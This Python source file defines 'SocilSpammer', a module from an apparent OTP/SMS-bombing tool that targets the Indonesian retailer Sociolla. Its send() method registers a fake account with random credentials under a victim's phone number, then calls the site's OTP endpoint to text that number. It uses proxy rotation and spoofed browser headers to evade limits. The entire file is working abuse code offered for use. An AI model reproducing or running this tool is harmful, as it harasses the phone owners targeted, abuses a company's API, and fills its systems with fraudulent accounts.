"""
Sociolla OTP spammer (Indonesia).
Refactored from original src/socil.py.
"""
import requests
from random import randrange as rg
from src.base import BaseSpammer


class SocilSpammer(BaseSpammer):
    name = "Sociolla"
    country = "ID"

    _REG_URL = "https://soco-api.sociolla.com/auth/register"
    _OTP_URL = "https://soco-api.sociolla.com/auth/otp/code"
    _BASE_HEADERS = {
        "Host": "soco-api.sociolla.com",
        "Connection": "keep-alive",
        "Origin": "https://www.sociolla.com",
        "User-Agent": "Mozilla/5.0 (Linux; Android 7.0; Redmi Note 4) AppleWebKit/537.36 Chrome/77.0 Mobile Safari/537.36",
        "Content-Type": "application/json;charset=UTF-8",
        "Accept": "application/json, text/plain, */*",
        "session_id": "c970c955-79d1-45fd-840c-9082650a7a89",
        "SOC-PLATFORM": "sociolla-web-mobile",
        "Referer": "https://www.sociolla.com/",
        "Accept-Language": "id-ID,id;q=0.9,en-US;q=0.8",
    }

    def _normalize(self, phone: str) -> str:
        if phone.startswith("0"):
            return phone[1:]
        if phone.startswith("62"):
            return phone[2:]
        return phone

    def send(self, phone: str) -> bool:
        num = self._normalize(phone)
        ses = requests.Session()
        proxies = None
        if self.proxy:
            p = self.proxy.get_proxy()
            if p:
                proxies = {"http": p, "https": p}

        try:
            reg = ses.post(
                self._REG_URL,
                json={
                    "acquisition_source": "sociolla-web-mobile",
                    "email": f"noobie{rg(9999)}@mail.com",
                    "user_name": f"noobiegans{rg(9999)}",
                    "password": f"noobie{rg(9999)}",
                    "first_name": f"Noobie{rg(999)}",
                    "last_name": f"Gans{rg(999)}",
                    "gender": "Male",
                    "salute": "Mr",
                    "phone_no": num,
                },
                headers=self._BASE_HEADERS,
                proxies=proxies,
                timeout=10,
            )
            token = reg.json()["data"]["token"]
            otp_headers = {**self._BASE_HEADERS, "Authorization": f"Bearer {token}"}
            r = ses.post(
                self._OTP_URL,
                json={"mode": "sms", "entity": "phone_no"},
                headers=otp_headers,
                proxies=proxies,
                timeout=10,
            )
            return r.json().get("success", False)
        except Exception:
            return False
